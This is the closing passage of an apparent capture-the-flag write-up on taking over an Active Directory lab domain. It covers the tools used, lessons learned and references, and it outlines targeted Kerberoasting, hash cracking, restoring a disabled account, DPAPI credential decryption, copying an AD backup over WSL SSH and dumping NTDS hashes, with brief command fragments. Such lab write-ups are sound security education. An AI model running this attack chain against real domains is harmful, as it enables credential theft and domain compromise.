| **targetedKerberoast.py**    | Adding SPNs to `svc_winrm` / `lacey.miller` to roast them                 |
| **Hashcat**                  | Cracking `$krb5tgs$23` hashes (mode 13100)                                |
| **Evil-WinRM / evil-winrm-py**| Interactive WinRM shell over Kerberos / ccache                           |
| **bloodyAD**                 | Restoring deleted `todd.wolfe`, removing the `ACCOUNTDISABLE` flag        |
| **impacket-smbclient**       | Pulling toddler's DPAPI master key + credential blob from his profile     |
| **impacket-dpapi**           | Offline masterkey/credential decryption with Todd's password              |
| **SSH + scp**                | Logging into the WSL instance (port 2222) and exfiltrating the AD backup  |
| **impacket-secretsdump**     | `LOCAL` NTDS/SYSTEM/SECURITY dump → domain hashes                         |

---

## 7. Lessons Learned

1. **`STATUS_NOT_SUPPORTED` ≠ bad password** — When credentials *should* work but SMB refuses with `STATUS_NOT_SUPPORTED` (and NetExec reports `NTLM:False`), the answer is almost always "NTLM is disabled, use Kerberos." The fix is mechanical: `getTGT` → `export KRB5CCNAME` → add `-k`/`--use-kcache`/`-r` to every tool. Recognizing this early saved a lot of pointless password guessing.

2. **An access-review spreadsheet is a real-world finding** — A password-protected `.xlsx` on a share that a low-priv user can read is a classic. `football1` fell to rockyou instantly, and inside was a service-account password vault *and* the reset password of a deleted user. Always hunt for Office docs on readable shares and always feed them to `office2john`.

3. **No ready-made roastables just means you make one** — BloodHound showed zero kerberoastable/AS-REP objects, which can feel like a wall. But `svc_ldap` had `WriteSPN`, and that's enough to *manufacture* a roastable target. "Targeted" Kerberoasting (add SPN → request → roast → remove SPN) is a first-class technique, not a footnote.

4. **Restoring a deleted account does not re-enable it** — `bloodyAD set restore` brought `todd.wolfe` back, but he was still `ACCOUNTDISABLE`, which surfaced as the cryptic `TGT has been revoked`. Un-delete and re-enable are two separate steps: `restore` then `remove uac -f ACCOUNTDISABLE`. Small detail, wasted a lot of time otherwise.

5. **A dead-end shell can still be a live DPAPI path** — WinRM as Todd never worked, but his profile was on the share. Knowing his password let us decrypt his DPAPI master key and credential blobs entirely offline with `impacket-dpapi`. When a session fights you, ask "can I read this user's files instead of logging in as them?" — saved credentials in a profile don't need an interactive session.

6. **Read the notes *and* the port scan together** — The `Note.txt` talking about WSL backup tooling plus the lone `2222/SSH` Ubuntu service from recon were the same story. The `Backups` folder was ACL-locked to Jeremy, but WSL's `/mnt/c/` view bypassed that Windows ACL completely. Cross-referencing recon artifacts with in-box hints is what cracked this last stretch — the "wrong OS on the right box" is a feature, not noise.

7. **Dead ends are part of the path** — Lacey's uncrackable hash, her failed password change, the missing ADCS, Todd's un-restorable WinRM, and the ACL-locked Backups folder were all walls. Each one pushed us sideways to the next viable door (restore → DPAPI → WSL). The methodology lives in how the dead ends narrow the field.

---

## 8. References

- [HackTricks — Kerberos / getting tickets](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/index.html)
- [HackTricks — Kerberoasting (incl. targeted)](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/kerberoast.html)
- [HackTricks — Abusing ACLs / GenericWrite / WriteSPN](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/acl-persistence-abuse/index.html)
- [HackTricks — Restoring deleted AD objects](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/privileged-groups-and-token-privileges.html)
- [HackTricks — DPAPI extraction](https://book.hacktricks.wiki/en/windows-hardening/windows-local-privilege-escalation/dpapi-extracting-passwords.html)
- [targetedKerberoast — GitHub](https://github.com/ShutdownRepo/targetedKerberoast)
- [bloodyAD — GitHub](https://github.com/CravateRouge/bloodyAD)
- [MITRE ATT&CK — T1558.003 (Kerberoasting)](https://attack.mitre.org/techniques/T1558/003/)
- [MITRE ATT&CK — T1555.004 (Windows Credential Manager / DPAPI)](https://attack.mitre.org/techniques/T1555/004/)
- [MITRE ATT&CK — T1003.003 (OS Credential Dumping: NTDS)](https://attack.mitre.org/techniques/T1003/003/)
- [MITRE ATT&CK — T1550.002 (Pass the Hash)](https://attack.mitre.org/techniques/T1550/002/)
